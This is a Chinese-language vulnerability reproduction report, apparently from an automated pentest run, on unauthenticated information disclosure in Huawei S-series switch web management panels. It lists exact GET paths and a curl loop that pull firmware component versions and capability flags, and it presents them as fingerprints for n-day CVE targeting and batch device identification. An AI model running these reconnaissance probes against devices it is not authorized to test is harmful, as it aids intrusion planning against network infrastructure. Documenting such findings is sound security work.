# 华为 S 系列交换机 Web 管理面未认证信息泄露（固件组件栈 + 能力指纹）

## 前置条件
- 目标 443 开放华为 S 系列交换机 Web 管理面（EasyOperation 类），无需任何凭据。
- 自签证书，用 `-k`；本机有代理时必须 `--noproxy '*'` 直连（必要时 `--interface <物理网卡>` 绑源）。
- 无需登录：所有请求零 Cookie、零 Authorization。

## 复现步骤（每步都有明确判据）

### 步骤 1：确认是华为交换机管理面
```
GET /simple/view/login.html HTTP/1.1
Host: <TARGET-IP>
```
预期：`HTTP/1.1 200 OK`，`Server: SW-G16-01`（另一台为 SW-G15-01），`Last-Modified: Fri, 25 May 2018 07:55:34 GMT`，`Content-Encoding: gzip`，body gzip 9396B → 解压 49404B，含 `/s5500/`、`/s9300/`、`/senior/` 三套视图与 `var Version='b010'`。
判据：Server 头 `SW-G*-*` + /simple/view/ 路径结构 = 华为 S 系列 Web 管理面。

### 步骤 2：未认证读取固件开源组件清单（核心泄露点）
```
GET /simple/view/ossn.html HTTP/1.1
Host: <TARGET-IP>
```
预期：200，body 为 gzip 压缩的华为开源软件声明全文（约 42KB），逐条列举精确固件组件栈：
- Freescale P2041RDB U-Boot 2011.12
- Linux kernel 4.1.1
- Debian 8 / glibc 2.20
- OpenSSL 1.0.2k
- OpenSSH 7.2p2 / 7.4p1
- redis 3.0.7
- libcurl 7.54.0
- libxml2 2.9.4
- mbedTLS 2.2.0
- Python 2.7.3
判据：零凭据 200 + 组件版本清单 ⇒ 设备型号-固件版本可精确映射，直接喂 n-day 研判（本次据此查 cve_search/KB 未发现可用现成弹药，但指纹本身即可排除/锁定大量候选 CVE）。

### 步骤 3：未认证读取厂商与能力开关
```
GET /copyright/info.js HTTP/1.1
Host: <TARGET-IP>
```
预期：200（113B gzip），原文：
```js
var COPYRIGHT={manufacturer:"Huawei",support:{isSVFSupported:true,isEasyoptionSupported:true,isCloudSupported:true}};
```
判据：manufacturer=Huawei 确认厂商；三个 is*Supported 开关泄露 SVF/EasyOption/Cloud 管理能力面。

### 步骤 4：未认证读取管理 UI 语言包（管理功能面文案）
```
GET /simple/lang/lsw_lang_en.js HTTP/1.1
Host: <TARGET-IP>
```
预期：200，约 184KB gzip 语言包全文，可从中枚举管理功能项文案（`lsw_lang_*.js` 多语言同理）。

### 步骤 5：未认证读取车型/机箱脚本
```
GET /simple/spec/chassis.js HTTP/1.1
Host: <TARGET-IP>
```
预期：200 可读，泄露设备机型规格脚本。

### 步骤 6：横向确认同型设备
对第二台同型设备（如 .249，Server: SW-G15-01）重复步骤 2，同一登录页/同一证书/同一响应形态 ⇒ 批量指纹成立。

## 一键命令速查
```bash
for p in /simple/view/login.html /simple/view/ossn.html /copyright/info.js /simple/lang/lsw_lang_en.js /simple/spec/chassis.js; do
  echo "== $p"
  curl -k --noproxy '*' --interface en1 -sS -o /dev/null -w '%{http_code} %{size_download}B\n' "https://<TARGET-IP>$p"
done
curl -k --noproxy '*' -sS --compressed "https://<TARGET-IP>/simple/view/ossn.html" | grep -E 'Software|U-Boot|OpenSSL|OpenSSH|redis|Linux'
```

## 失败时的常见原因
- 403/重定向到别家页面：目标不是华为交换机管理面（或被前置网关接管）。
- 连接被代理劫持：确认加了 `--noproxy '*'`；云内网目标需绑物理网卡 `--interface`。
- body 乱码：响应是 gzip 的，用 `curl --compressed` 或手动解压后再 grep。
- `/copyright/info.js` 404：部分固件版本路径不同，可尝试 `/copyright/` 目录枚举。

## Provenance
2026-11-04 本次运行，macOS 执行机经 en1(192.168.2.101) 直连 curl -k --noproxy '*'，逐发响应落盘 data/tasks/4/i1975/。证据原文：ossn.html 正文列举 "Software: ... Freescale P2041RDB U-Boot 2011.12 / Linux kernel 4.1.1 / OpenSSL 1.0.2k / OpenSSH 7.2p2 / redis 3.0.7"；info.js 113B gzip 原文如上；.249 同型。
